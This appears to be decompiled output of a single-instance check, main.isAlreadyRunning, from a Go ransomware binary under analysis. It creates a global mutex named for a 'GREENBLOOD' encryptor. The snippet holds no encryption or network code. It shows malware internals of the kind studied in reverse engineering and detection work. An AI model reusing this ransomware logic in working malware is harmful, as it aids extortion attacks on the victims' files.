
/* WARNING: Restarted to delay deadcode elimination for space: stack */
/* WARNING: Unknown calling convention */
/* Name: main.isAlreadyRunning
   Start: 004dd4a0
   End: 004dd600 */

void main_isAlreadyRunning(void)

{
  char extraout_AL;
  windows_LazyDLL *extraout_RAX;
  windows_LazyProc *extraout_RAX_00;
  windows_LazyProc *extraout_RAX_01;
  undefined8 extraout_RAX_02;
  int extraout_RAX_03;
  undefined **extraout_RAX_04;
  undefined8 extraout_RBX;
  int *extraout_R11;
  int unaff_R14;
  code *local_38 [2];
  windows_LazyProc *local_28;
  windows_LazyDLL *local_20;
  undefined8 local_18;
  code **local_10;
  
                    /* /root/victims/ransom/daf/enc.go:892 */
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:892 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:893 */
                    /* {@url https://github.com/golang/sys/blob/v0.40.0/windows/dll_windows.go#L278}
                        */
  runtime_newobject(&datatype_Struct_windows_LazyDLL);
  (extraout_RAX->Name).__length = 0xc;
  (extraout_RAX->Name).__data = "kernel32.dll";
  local_20 = extraout_RAX;
                    /* /root/victims/ransom/daf/enc.go:894 */
                    /* {@url https://github.com/golang/sys/blob/v0.40.0/windows/dll_windows.go#L270}
                        */
  runtime_newobject(&datatype_Struct_windows_LazyProc);
  local_28 = extraout_RAX_00;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *extraout_R11 = (int)local_20;
    local_28 = extraout_RAX_01;
  }
  local_28->l = local_20;
  (local_28->Name).__length = 0xc;
  (local_28->Name).__data = "CreateMutexW";
                    /* /root/victims/ransom/daf/enc.go:900 */
  syscall_StringToUTF16Ptr("Global\\GREENBLOOD_ENCRYPTOR_MUTEX_2A3B4C5D",0x2a);
  local_18 = extraout_RAX_02;
                    /* /root/victims/ransom/daf/enc.go:897 */
  runtime_newobject(&datatype_Array__3_uintptr);
                    /* /root/victims/ransom/daf/enc.go:900 */
  *(undefined8 *)(extraout_RAX_03 + 0x10) = local_18;
                    /* /root/victims/ransom/daf/enc.go:897 */
  golang_org_x_sys_windows___LazyProc__Call(local_28,extraout_RAX_03,3,3);
                    /* /root/victims/ransom/daf/enc.go:903 */
  golang_org_x_sys_windows_GetLastError();
  if ((extraout_RAX_04 == &go_itab_syscall_Errno_error) &&
     (runtime_ifaceeq(&go_itab_syscall_Errno_error,extraout_RBX,&DAT_0055f8a0), extraout_AL != '\0')
     ) {
                    /* /root/victims/ransom/daf/enc.go:904 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:907 */
  local_38[0] = main_isAlreadyRunning_deferwrap1;
  local_10 = local_38;
                    /* /root/victims/ransom/daf/enc.go:908 */
  main_isAlreadyRunning_deferwrap1();
  return;
}

